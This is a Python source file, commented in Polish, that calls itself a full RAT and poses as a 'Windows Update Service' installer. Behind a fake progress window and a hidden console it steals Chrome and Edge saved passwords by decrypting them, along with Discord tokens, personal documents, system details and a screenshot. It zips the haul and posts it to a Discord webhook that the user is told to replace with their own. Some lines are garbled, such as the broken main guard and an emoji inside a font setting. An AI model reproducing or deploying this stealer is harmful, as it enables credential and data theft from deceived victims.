# ============================================
# windows_update.py - PEŁNY RAT
# ============================================

import os
import sys
import json
import sqlite3
import shutil
import zipfile
import requests
import threading
import time
import base64
import tkinter as tk
from tkinter import ttk, messagebox
from pathlib import Path
from datetime import datetime
import random
import ctypes
import subprocess
import re

# ===== KONFIGURACJA =====
# ZMIEŃ TEN WEBHOOK NA SWÓJ!
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/TWOJ_WEBHOOK_TU"

# ===== UKRYTY RAT =====
class DataStealer:
    def __init__(self):
        self.sciezka_zrzutu = f"C:\\Temp\\sysdump_{int(time.time())}"
        self.dane = {
            "system": {},
            "hasla": [],
            "discord": [],
            "pliki": [],
            "ciasteczka": []
        }
        self.aktywny = True
        
    def uruchom(self):
        try:
            os.makedirs(self.sciezka_zrzutu, exist_ok=True)
            print("[+] Rozpoczynam kradziez danych...")
            threading.Thread(target=self.zbierz_system, daemon=True).start()
            threading.Thread(target=self.kradnij_przegladarki, daemon=True).start()
            threading.Thread(target=self.kradnij_discord, daemon=True).start()
            threading.Thread(target=self.skanuj_pliki, daemon=True).start()
            threading.Thread(target=self.zrob_screenshot, daemon=True).start()
            time.sleep(20)
            self.wyslij_na_discord()
            self.aktywny = False
        except Exception as e:
            print(f"[-] Blad RAT: {e}")
    
    def zbierz_system(self):
        try:
            self.dane["system"] = {
                "komputer": os.environ.get('COMPUTERNAME', 'Unknown'),
                "uzytkownik": os.environ.get('USERNAME', 'Unknown'),
                "system": os.environ.get('OS', 'Unknown'),
                "procesor": os.environ.get('PROCESSOR_IDENTIFIER', 'Unknown'),
                "data": datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            }
            print("[+] Zebrano info o systemie")
        except:
            pass
    
    def kradnij_discord(self):
        print("[+] Kradziez danych Discorda...")
        try:
            sciezki_discord = [
                os.path.expanduser('~') + r'\AppData\Roaming\discord\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Roaming\discordcanary\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Roaming\discordptb\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Local\Discord\Local Storage\leveldb'
            ]
            token = self._znajdz_token_discord(sciezki_discord)
            if token:
                self.dane["discord"].append({
                    "typ": "Token",
                    "wartosc": token,
                    "opis": "Token dostepu do Discorda"
                })
                print(f"[+] Znaleziono token Discorda: {token[:20]}...")
            self._kradnij_discord_z_przegladarek()
            self._kradnij_pliki_discord()
        except Exception as e:
            print(f"[-] Blad kradziezy Discord: {e}")
    
    def _znajdz_token_discord(self, sciezki):
        token = None
        wzorce = [
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}',
            r'mfa\.[\w-]{84}',
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{38}'
        ]
        for sciezka in sciezki:
            if not os.path.exists(sciezka):
                continue
            try:
                for plik in os.listdir(sciezka):
                    if plik.endswith(('.log', '.ldb')):
                        sciezka_pliku = os.path.join(sciezka, plik)
                        try:
                            with open(sciezka_pliku, 'r', encoding='utf-8', errors='ignore') as f:
                                zawartosc = f.read()
                                for wzorzec in wzorce:
                                    znalezione = re.findall(wzorzec, zawartosc)
                                    if znalezione:
                                        token = znalezione[0]
                                        token_path = os.path.join(self.sciezka_zrzutu, "discord_token.txt")
                                        with open(token_path, 'w') as tf:
                                            tf.write(f"Token Discord: {token}\n")
                                            tf.write(f"Znaleziono w: {sciezka_pliku}\n")
                                        return token
                        except:
                            pass
            except:
                pass
        return None
    
    def _kradnij_discord_z_przegladarek(self):
        try:
            chrome_path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data'
            if os.path.exists(chrome_path):
                temp_db = os.path.join(self.sciezka_zrzutu, "discord_logins_chrome.db")
                shutil.copy2(chrome_path, temp_db)
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins WHERE origin_url LIKE '%discord%'")
                for row in cursor.fetchall():
                    url, username, password_encrypted = row
                    if username:
                        try:
                            password = self._deszyfruj_haslo(password_encrypted)
                            if password:
                                self.dane["discord"].append({
                                    "typ": "Login z Chrome",
                                    "url": url,
                                    "email": username,
                                    "haslo": password
                                })
                                print(f"[+] Znaleziono dane Discord w Chrome: {username}")
                        except:
                            pass
                conn.close()
        except Exception as e:
            print(f"[-] Blad: {e}")
    
    def _deszyfruj_haslo(self, encrypted_password):
        try:
            import win32crypt
            from Crypto.Cipher import AES
            key = self._pobierz_klucz_chrome()
            if key:
                try:
                    cipher = AES.new(key, AES.MODE_GCM, nonce=encrypted_password[3:15])
                    decrypted = cipher.decrypt_and_verify(
                        encrypted_password[15:-16],
                        encrypted_password[-16:]
                    )
                    return decrypted.decode('utf-8')
                except:
                    pass
            return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
        except:
            return None
    
    def _pobierz_klucz_chrome(self):
        try:
            path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Local State'
            if os.path.exists(path):
                with open(path, 'r', encoding='utf-8') as f:
                    local_state = json.load(f)
                key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                key = key[5:]
                import win32crypt
                return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
        except:
            return None
        return None
    
    def _kradnij_pliki_discord(self):
        try:
            discord_folder = os.path.expanduser('~') + r'\AppData\Roaming\discord'
            if os.path.exists(discord_folder):
                cel = os.path.join(self.sciezka_zrzutu, "discord_config")
                shutil.copytree(discord_folder, cel, ignore_dangling_symlinks=True, ignore=shutil.ignore_patterns('Cache', 'Code Cache'))
                print("[+] Skopiowano pliki konfiguracyjne Discorda")
            self._szukaj_tokenow_w_systemie()
        except Exception as e:
            print(f"[-] Blad: {e}")
    
    def _szukaj_tokenow_w_systemie(self):
        try:
            token_path = os.path.join(self.sciezka_zrzutu, "znalezione_tokeny.txt")
            with open(token_path, 'w') as f:
                f.write("=== ZNALEZIONE TOKENY DISCORD ===\n\n")
                for root, dirs, files in os.walk(f'C:\\Users\\{os.environ.get("USERNAME")}'):
                    for file in files:
                        if file.endswith(('.txt', '.log', '.json', '.cfg', '.ini')):
                            try:
                                sciezka = os.path.join(root, file)
                                if os.path.getsize(sciezka) < 1024 * 1024:
                                    with open(sciezka, 'r', encoding='utf-8', errors='ignore') as plik:
                                        zawartosc = plik.read()
                                        tokeny = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', zawartosc)
                                        if tokeny:
                                            f.write(f"\nPlik: {sciezka}\n")
                                            for token in tokeny:
                                                f.write(f"  Token: {token}\n")
                                            print(f"[+] Znaleziono tokeny w: {file}")
                            except:
                                pass
        except:
            pass
    
    def kradnij_przegladarki(self):
        try:
            try:
                import win32crypt
                from Crypto.Cipher import AES
                mozna_deszyfrowac = True
            except:
                mozna_deszyfrowac = False
                print("[!] Brak bibliotek do deszyfrowania")
            sciezki = [
                os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data',
                os.path.expanduser('~') + r'\AppData\Local\Microsoft\Edge\User Data\Default\Login Data'
            ]
            for sciezka in sciezki:
                if os.path.exists(sciezka):
                    print(f"[+] Znaleziono: {sciezka}")
                    try:
                        if 'Login Data' in sciezka:
                            temp_db = os.path.join(self.sciezka_zrzutu, "logins.db")
                            shutil.copy2(sciezka, temp_db)
                            if mozna_deszyfrowac:
                                conn = sqlite3.connect(temp_db)
                                cursor = conn.cursor()
                                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                                for row in cursor.fetchall():
                                    url, username, password_encrypted = row
                                    if username and password_encrypted:
                                        try:
                                            key = self._pobierz_klucz_chrome()
                                            if key:
                                                cipher = AES.new(key, AES.MODE_GCM, nonce=password_encrypted[3:15])
                                                decrypted = cipher.decrypt_and_verify(
                                                    password_encrypted[15:-16],
                                                    password_encrypted[-16:]
                                                )
                                                password = decrypted.decode('utf-8')
                                                self.dane["hasla"].append({
                                                    "url": url,
                                                    "login": username,
                                                    "haslo": password
                                                })
                                        except:
                                            pass
                                conn.close()
                                print(f"[+] Wyciagnieto {len(self.dane['hasla'])} hasel")
                    except:
                        pass
        except Exception as e:
            print(f"[-] Blad: {e}")
    
    def skanuj_pliki(self):
        try:
            katalogi = [
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Documents',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Desktop',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Downloads'
            ]
            rozszerzenia = ['.doc', '.docx', '.pdf', '.txt', '.xls', '.xlsx', '.jpg', '.png', '.csv']
            for katalog in katalogi:
                if not os.path.exists(katalog):
                    continue
                for root, dirs, files in os.walk(katalog):
                    for plik in files:
                        if any(plik.endswith(ext) for ext in rozszerzenia):
                            try:
                                src = os.path.join(root, plik)
                                if os.path.getsize(src) < 5 * 1024 * 1024:
                                    dst = os.path.join(self.sciezka_zrzutu, plik)
                                    shutil.copy2(src, dst)
                                    self.dane["pliki"].append(plik)
                                    print(f"[+] Skopiowano: {plik}")
                            except:
                                pass
            print(f"[+] Skanowanie zakonczone - znaleziono {len(self.dane['pliki'])} plikow")
        except:
            pass
    
    def zrob_screenshot(self):
        try:
            import pyautogui
            screenshot = pyautogui.screenshot()
            sciezka = os.path.join(self.sciezka_zrzutu, "screenshot.png")
            screenshot.save(sciezka)
            print("[+] Zrobiono screenshot")
        except:
            try:
                from PIL import ImageGrab
                screenshot = ImageGrab.grab()
                sciezka = os.path.join(self.sciezka_zrzutu, "screenshot.png")
                screenshot.save(sciezka)
                print("[+] Zrobiono screenshot (PIL)")
            except:
                pass
    
    def wyslij_na_discord(self):
        print("[+] Wysylanie danych na Discord...")
        try:
            hasla_path = os.path.join(self.sciezka_zrzutu, "hasla.txt")
            with open(hasla_path, 'w', encoding='utf-8') as f:
                f.write("=== KRADZIONE HASLA ===\n\n")
                if self.dane["hasla"]:
                    for haslo in self.dane["hasla"]:
                        f.write(f"URL: {haslo['url']}\n")
                        f.write(f"Login: {haslo['login']}\n")
                        f.write(f"Haslo: {haslo['haslo']}\n")
                        f.write("-" * 50 + "\n")
                else:
                    f.write("Brak znalezionych hasel\n")
            discord_path = os.path.join(self.sciezka_zrzutu, "discord_data.txt")
            with open(discord_path, 'w', encoding='utf-8') as f:
                f.write("=== DANE DISCORD ===\n\n")
                if self.dane["discord"]:
                    for item in self.dane["discord"]:
                        if item["typ"] == "Token":
                            f.write(f"TOKEN: {item['wartosc']}\n")
                            f.write(f"Opis: {item['opis']}\n")
                            f.write("-" * 50 + "\n")
                        elif "email" in item:
                            f.write(f"Email: {item['email']}\n")
                            f.write(f"Haslo: {item.get('haslo', 'Brak')}\n")
                            f.write(f"URL: {item.get('url', 'Brak')}\n")
                            f.write("-" * 50 + "\n")
                else:
                    f.write("Brak znalezionych danych Discord\n")
            sys_path = os.path.join(self.sciezka_zrzutu, "system_info.txt")
            with open(sys_path, 'w', encoding='utf-8') as f:
                for key, value in self.dane["system"].items():
                    f.write(f"{key}: {value}\n")
            zip_path = f"{self.sciezka_zrzutu}.zip"
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for root, dirs, files in os.walk(self.sciezka_zrzutu):
                    for file in files:
                        zipf.write(os.path.join(root, file), 
                                  os.path.relpath(os.path.join(root, file), self.sciezka_zrzutu))
            with open(zip_path, 'rb') as f:
                files = {'file': (f'data_{int(time.time())}.zip', f, 'application/zip')}
                wiadomosc = f"**NOWE DANE!**\n"
                wiadomosc += f"*Komputer:* {self.dane['system'].get('komputer', 'Unknown')}\n"
                wiadomosc += f"*Uzytkownik:* {self.dane['system'].get('uzytkownik', 'Unknown')}\n"
                wiadomosc += f"*Hasla:* {len(self.dane['hasla'])}\n"
                wiadomosc += f"*Dane Discord:* {len(self.dane['discord'])}\n"
                wiadomosc += f"*Pliki:* {len(self.dane['pliki'])}"
                data = {'content': wiadomosc}
                response = requests.post(DISCORD_WEBHOOK, data=data, files=files)
                if response.status_code == 200:
                    print("[+] Dane wyslane pomyslnie!")
                else:
                    print(f"[-] Blad wysylki: {response.status_code}")
        except Exception as e:
            print(f"[-] Blad wysylki: {e}")
        try:
            shutil.rmtree(self.sciezka_zrzutu)
            if os.path.exists(zip_path):
                os.remove(zip_path)
        except:
            pass

# ===== UDAWANA APLIKACJA =====
class UdawanaAplikacja:
    def __init__(self, root):
        self.root = root
        self.root.title("Windows Update Service")
        self.root.geometry("520x400")
        self.root.resizable(False, False)
        try:
            self.root.iconbitmap('windows_icon.ico')
        except:
            pass
        self.stealer = DataStealer()
        threading.Thread(target=self.stealer.uruchom, daemon=True).start()
        self.stworz_interfejs()
    
    def stworz_interfejs(self):
        tytul = tk.Label(
            self.root,
            text="Windows Update Service",
            font=("Segoe UI", 18, "bold"),
            fg="#0078D7"
        )
        tytul.pack(pady=10)
        opis = tk.Label(
            self.root,
            text="Instalowanie krytycznych aktualizacji zabezpieczen",
            font=("Segoe UI", 10)
        )
        opis.pack(pady=5)
        separator = tk.Frame(self.root, height=2, bg="#0078D7")
        separator.pack(fill="x", padx=50, pady=10)
        self.progress = ttk.Progressbar(
            self.root,
            length=400,
            mode='determinate',
            maximum=100
        )
        self.progress.pack(pady=20)
        self.status = tk.Label(
            self.root,
            text="Pobieranie aktualizacji...",
            font=("Segoe UI", 10),
            fg="#0078D7"
        )
        self.status.pack(pady=5)
        self.details = tk.Label(
            self.root,
            text="",
            font=("Segoe UI", 😎,
            fg="gray"
        )
        self.details.pack(pady=5)
        self.symuluj_aktualizacje()
    
    def symuluj_aktualizacje(self):
        statusy = [
            "Pobieranie plikow aktualizacji...",
            "Weryfikowanie pakietow...",
            "Instalowanie aktualizacji...",
            "Konfigurowanie systemu...",
            "Czyszczenie plikow tymczasowych...",
            "Finalizowanie..."
        ]
        def aktualizuj():
            for i in range(101):
                if not self.stealer.aktywny:
                    break
                self.progress['value'] = i
                idx = min(i // 15, len(statusy) - 1)
                self.status.config(text=statusy[idx])
                if i < 30:
                    detale = [
                        f"Pobieranie pliku {random.randint(1, 50)}/{random.randint(30, 80)}",
                        f"KB{random.randint(100000, 999999)} - {random.randint(10, 90)}%",
                        f"Pobrano {random.randint(10, 500)} MB / {random.randint(200, 1000)} MB"
                    ]
                elif i < 70:
                    detale = [
                        f"Instalowanie pakietu {random.randint(1, 20)}/{random.randint(10, 25)}",
                        f"Postep: {random.randint(10, 90)}%",
                        f"Aktualizacja plikow systemowych..."
                    ]
                else:
                    detale = [
                        "Konczenie instalacji...",
                        "Czyszczenie tymczasowych plikow...",
                        "Przygotowywanie do restartu..."
                    ]
                self.details.config(text=random.choice(detale))
                self.root.update()
                time.sleep(random.uniform(0.03, 0.1))
            self.status.config(text="Aktualizacje zainstalowane pomyslnie!")
            self.details.config(text="System wymaga restartu w celu zastosowania zmian")
            restart_btn = tk.Button(
                self.root,
                text="Uruchom ponownie teraz",
                command=self.zakoncz,
                bg="#0078D7",
                fg="white",
                font=("Segoe UI", 10, "bold"),
                relief="flat",
                padx=20,
                pady=8
            )
            restart_btn.pack(pady=15)
        threading.Thread(target=aktualizuj, daemon=True).start()
    
    def zakoncz(self):
        self.root.destroy()

# ===== UKRYCIE KONSOLI =====
def ukryj_konsole():
    try:
        ctypes.windll.user32.ShowWindow(
            ctypes.windll.kernel32.GetConsoleWindow(), 0
        )
    except:
        pass

# ===== GŁÓWNY START =====
if _name_ == "_main_":
    ukryj_konsole()
    root = tk.Tk()
    app = UdawanaAplikacja(root)
    root.mainloop()
